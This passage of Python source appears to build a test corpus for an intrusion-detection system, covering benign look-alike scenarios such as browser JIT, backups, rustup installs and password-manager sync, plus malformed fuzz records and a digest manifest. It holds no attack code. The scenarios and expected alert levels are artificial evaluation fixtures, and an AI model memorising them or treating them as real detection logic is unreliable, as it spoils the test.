        scenario_id="B02_BROWSER_WASM_JIT_DOWNLOADS",
        category="benign", title="Browser WebAssembly JIT + Wayland SHM + Downloads",
        description="Normal browser RWX JIT pages + Wayland memfd + 40 parallel HTTPS tabs.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_MEMORY, "hearthmem", "mem.signed_browser_jit_rwx", TAC_DEFENSE_EVASION, 2.2,
                      pid=5002, start_ns=502, lineage_id=502, cause_key=22001, benign_role="browser"),
            MeshEvent(t0 + 1 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.wayland_shm_memfd", TAC_EXECUTION, 1.2,
                      pid=5002, start_ns=502, lineage_id=502, cause_key=22002, benign_role="browser"),
            MeshEvent(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.parallel_quic_443", TAC_EXFIL_C2, 1.1,
                      pid=5002, start_ns=502, lineage_id=502, peer_hash=0x5002, cause_key=22003, benign_role="browser"),
        ),
    ))

    # B03: Timeshift / Borg / Rsync Backup reading 30 dormant cold files + compressed archive writes
    b03_events = [
        MeshEvent(t0 + i * 250 * MS, PLANE_DECEPTION, "deception", "deception.verified_backup_cold_read",
                  TAC_RECON, 1.4, pid=5003, start_ns=503, lineage_id=503, artifact_ino=7000 + i,
                  cause_key=23000 + i, benign_role="backup")
        for i in range(15)
    ] + [
        MeshEvent(t0 + 5 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.backup_compressed_write",
                  TAC_IMPACT, 1.9, pid=5003, start_ns=503, lineage_id=503, cause_key=23100, benign_role="backup"),
    ]
    twins.append(Scenario(
        scenario_id="B03_TIMESHIFT_BORG_BACKUP_SWEEP",
        category="benign", title="Timeshift / Borg / Rsync Backup Sweep",
        description="Verified backup tool reads dormant documents and writes high-entropy zstd archives.",
        expected_min_level=0, expected_max_level=2, events=tuple(b03_events),
    ))

    # B04: Legitimate Clipboard Copy-and-Run (rustup.rs verified TLS/provider -> clean binary)
    twins.append(Scenario(
        scenario_id="B04_CLIPBOARD_DEV_DOCS_COPY_AND_RUN",
        category="benign", title="Legitimate Rustup/Docker Clipboard Copy & Terminal Run",
        description="User copies verified sh.rustup.rs installer; HearthShell informational note + clean HearthMem.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_INTENT, "hearthshell", "shell.verified_provider_pipe", TAC_INITIAL_ACCESS, 1.9,
                      pid=0, start_ns=0, lineage_id=0, peer_hash=0x5004, cause_key=24001, edge_kind="clipboard", benign_role="pkg"),
            MeshEvent(t0 + 4 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.shell_installer_run", TAC_EXECUTION, 1.4,
                      pid=5004, start_ns=504, lineage_id=504, peer_hash=0x5004, cause_key=24002, edge_kind="clipboard_exec", benign_role="pkg"),
            MeshEvent(t0 + 5 * SEC, PLANE_NETWORK, "hearthwall", "wall.verified_cdn_tls", TAC_EXFIL_C2, 0.7,
                      pid=5004, start_ns=504, lineage_id=504, peer_hash=0x5004, cause_key=24003, benign_role="pkg"),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_MEM_INSPECT, match_pid=5004,
                valid_from_ns=t0, valid_until_ns=t0 + 30 * SEC,
                response_event=MeshEvent(
                    t0 + 4 * SEC + 10 * MS, PLANE_MEMORY, "hearthmem", "mem.clean_signed_elf",
                    TAC_DEFENSE_EVASION, 0.4, pid=5004, start_ns=504, lineage_id=504, cause_key=24099, benign_role="pkg",
                ),
            ),
        ),
    ))

    # B05: Steam / Proton Gaming (DXVK JIT + shader writes + UDP P2P)
    twins.append(Scenario(
        scenario_id="B05_STEAM_PROTON_GAMING_ANTICHEAT",
        category="benign", title="Steam + Proton Gaming DXVK JIT & UDP P2P",
        description="Proton Wine binary maps JIT pages, compiles shader cache, and opens high-rate UDP gaming sockets.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_MEMORY, "hearthmem", "mem.proton_dxvk_jit", TAC_DEFENSE_EVASION, 2.4,
                      pid=5005, start_ns=505, lineage_id=505, cause_key=25001, benign_role="gaming"),
            MeshEvent(t0 + 1 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.shader_cache_burst", TAC_IMPACT, 1.3,
                      pid=5005, start_ns=505, lineage_id=505, cause_key=25002, benign_role="gaming"),
            MeshEvent(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.gaming_udp_nat", TAC_EXFIL_C2, 1.0,
                      pid=5005, start_ns=505, lineage_id=505, peer_hash=0x5005, cause_key=25003, benign_role="gaming"),
        ),
    ))

    # B06: IDE Language Server + Ripgrep indexing workspace
    twins.append(Scenario(
        scenario_id="B06_IDE_LSP_RIPGREP_INDEXING",
        category="benign", title="IDE Language Server + Ripgrep Workspace Indexing",
        description="Rapidly spawns linters and reads thousands of workspace source files.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.lsp_fast_forks", TAC_EXECUTION, 1.5,
                      pid=5006, start_ns=506, lineage_id=506, cause_key=26001, benign_role="ide"),
            MeshEvent(t0 + 1 * SEC, PLANE_DECEPTION, "deception", "deception.workspace_scan_benign", TAC_RECON, 1.2,
                      pid=5006, start_ns=506, lineage_id=506, cause_key=26002, benign_role="ide"),
        ),
    ))

    # B07: APT / Flatpak System Upgrade touching /usr & systemd units
    twins.append(Scenario(
        scenario_id="B07_APT_FLATPAK_SYSTEM_UPGRADE",
        category="benign", title="Verified Distribution APT / Flatpak Package Upgrade",
        description="Signed package manager updates binaries, systemd units, and .pth files.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.dpkg_unit_update", TAC_PERSISTENCE, 1.8,
                      pid=5007, start_ns=507, lineage_id=507, artifact_ino=7007, cause_key=27001, benign_role="pkg"),
            MeshEvent(t0 + 1 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.pkg_persist_refresh", TAC_PERSISTENCE, 1.6,
                      pid=5007, start_ns=507, lineage_id=507, artifact_ino=7007, cause_key=27002, benign_role="pkg"),
            MeshEvent(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.distro_mirror_https", TAC_EXFIL_C2, 0.5,
                      pid=5007, start_ns=507, lineage_id=507, peer_hash=0x5007, cause_key=27003, benign_role="pkg"),
        ),
    ))

    # B08: Correlated Single-Cause Burst (4 subsystems firing on the EXACT same benign event!)
    # Directly falsifies naive independent Bayesian multiplication (M2)!
    twins.append(Scenario(
        scenario_id="B08_CORRELATED_SINGLE_CAUSE_BURST",
        category="benign", title="Correlated 4-Sensor Same-Cause Burst (Anti-Double-Counting Twin)",
        description="One benign high-entropy archive save triggers 4 correlated moderate notices carrying the same cause_key=28001.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.archive_write_burst", TAC_IMPACT, 3.6,
                      pid=5008, start_ns=508, lineage_id=508, artifact_ino=7008, cause_key=28001),
            MeshEvent(t0 + 5 * MS, PLANE_IMMUNE, "hearth_immune", "immune.entropy_write_spike", TAC_IMPACT, 3.6,
                      pid=5008, start_ns=508, lineage_id=508, artifact_ino=7008, cause_key=28001),
            MeshEvent(t0 + 10 * MS, PLANE_DECEPTION, "deception", "deception.archive_dir_modify", TAC_IMPACT, 3.6,
                      pid=5008, start_ns=508, lineage_id=508, artifact_ino=7008, cause_key=28001),
            MeshEvent(t0 + 15 * MS, PLANE_STATIC, "hearthprobe", "probe.archive_high_entropy", TAC_IMPACT, 3.6,
                      pid=5008, start_ns=508, lineage_id=508, artifact_ino=7008, cause_key=28001),
        ),
    ))

    # B09: Legitimate Exposed HTTPS/SSH Server Under Normal Traffic + Worker Reload
    twins.append(Scenario(
        scenario_id="B09_BENIGN_EXPOSED_HTTPS_SERVER_LOAD",
        category="benign", title="Legitimate Exposed HTTPS/SSH Server Worker Reload",
        description="Normal client traffic to port 443 + clean nginx/node worker reload.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_NETWORK, "hearthwall_v2", "wall.inbound.normal_https_burst", TAC_INITIAL_ACCESS, 1.3,
                      pid=5009, start_ns=509, lineage_id=509, peer_hash=0x5009, cause_key=29001, benign_role="server"),
            MeshEvent(t0 + 200 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.worker_graceful_fork", TAC_EXECUTION, 1.1,
                      pid=50090, start_ns=5090, lineage_id=509, cause_key=29002, benign_role="server"),
        ),
    ))

    # B10: KeePassXC / GPG / SSH Password Manager Encrypted Vault Sync
    twins.append(Scenario(
        scenario_id="B10_GPG_SSH_PASSWORD_MANAGER_SYNC",
        category="benign", title="KeePassXC / GPG Encrypted Vault Cloud Sync",
        description="Verified password manager reads local keystore, writes high-entropy .kdbx, and syncs over TLS.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.vault_cred_open", TAC_CREDENTIAL, 2.2,
                      pid=5010, start_ns=510, lineage_id=510, cause_key=30001, benign_role="pwdmgr"),
            MeshEvent(t0 + 1 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.kdbx_entropy_save", TAC_IMPACT, 2.1,
                      pid=5010, start_ns=510, lineage_id=510, cause_key=30002, benign_role="pwdmgr"),
            MeshEvent(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.webdav_sync_tls", TAC_EXFIL_C2, 1.5,
                      pid=5010, start_ns=510, lineage_id=510, peer_hash=0x5010, cause_key=30003, benign_role="pwdmgr"),
        ),
    ))

    # B11: Podman / Docker Container Build (userns + overlay mount)
    twins.append(Scenario(
        scenario_id="B11_DOCKER_PODMAN_BUILD_CONTAINERS",
        category="benign", title="Podman / Docker Rootless Container Build (userns)",
        description="Rootless container builder invokes unshare/userns and pulls layers.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEvent(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.podman_userns", TAC_PRIV_ESC, 2.4,
                      pid=5011, start_ns=511, lineage_id=511, cause_key=31001, benign_role="container"),
            MeshEvent(t0 + 1 * SEC, PLANE_NETWORK, "hearthwall", "wall.oci_registry_pull", TAC_EXFIL_C2, 0.8,
                      pid=5011, start_ns=511, lineage_id=511, peer_hash=0x5011, cause_key=31002, benign_role="container"),
        ),
    ))

    # B12: Single-Plane Noisy Detector False Alarm (10 repeated alerts on 1 plane only!)
    b12_events = [
        MeshEvent(t0 + i * 500 * MS, PLANE_NETWORK, "hearthwall", "wall.noisy_heuristic_fp",
                  TAC_EXFIL_C2, 5.5, pid=5012, start_ns=512, lineage_id=512, peer_hash=0x5012 + i,
                  cause_key=32000 + i)
        for i in range(10)
    ]
    twins.append(Scenario(
        scenario_id="B12_SINGLE_PLANE_NOISY_FALSE_ALARM",
        category="benign", title="Single-Plane Noisy Heuristic Spam (Per-Plane Cap Twin)",
        description="One noisy heuristic fires 10 alerts on Network plane alone while all other 4 physical planes are silent/clean.",
        expected_min_level=0, expected_max_level=2, events=tuple(b12_events),
    ))

    return twins


def build_fuzz_events(count: int = 250) -> list[dict[str, Any]]:
    """Build 250 deterministic adversarial malformed cross-plane fuzz records (FRLA)."""
    out: list[dict[str, Any]] = []
    weird_planes = ["", "unknown", "KERNEL", "\x00bad", "static" * 30, PLANE_KERNEL, PLANE_MEMORY, PLANE_NETWORK]
    weird_evals: list[Any] = [float("nan"), float("inf"), float("-inf"), -999.0, 0.0, 1e300, "bad", None, 4.5]
    weird_ts: list[Any] = [-1, 0, (1 << 64) - 1, (1 << 70), "now", 500 * SEC, 100 * SEC, 999 * SEC]
    for i in range(count):
        out.append({
            "ts_ns": weird_ts[i % len(weird_ts)],
            "plane": weird_planes[i % len(weird_planes)],
            "subsystem": "fuzz" if i % 3 else ("x" * 256),
            "rule_id": f"fuzz.rule_{i}" if i % 5 else "",
            "tactic": TAC_EXECUTION if i % 2 else "bad_tactic",
            "e_value": weird_evals[i % len(weird_evals)],
            "pid": -5 if i % 7 == 0 else (0 if i % 11 == 0 else (1 if i % 13 == 0 else (i % 65536))),
            "start_ns": 0 if i % 4 == 0 else i + 1,
            "lineage_id": -1 if i % 9 == 0 else (i % 1024),
            "artifact_ino": (1 << 63) if i % 17 == 0 else i,
            "peer_hash": i * 2654435761 & ((1 << 64) - 1),
            "cause_key": i % 19,
            "edge_kind": "file_write" if i % 6 == 0 else ("cycle_self" if i % 15 == 0 else ""),
            "target_pid": i % 65536,
            "target_lineage": i % 1024,
            "raw_secret_field": PRIVACY_CANARY if i % 10 == 0 else "",
        })
    return out


def corpus_manifest() -> dict[str, Any]:
    """Return canonical deduplicated SHA-256 digest manifest of Session 7 dev corpus."""
    threats = build_threat_scenarios()
    twins = build_benign_twins()
    digests: dict[str, str] = {}
    seen: set[str] = set()
    for sc in threats + twins:
        d = sc.digest_sha256()
        assert d not in seen, f"Duplicate scenario digest detected: {sc.scenario_id}"
        seen.add(d)
        digests[sc.scenario_id] = d
    return {
        "threat_count": len(threats),
        "benign_twin_count": len(twins),
        "unique_digests": len(seen),
        "digests": digests,
    }


if __name__ == "__main__":
    print(json.dumps(corpus_manifest(), indent=2))
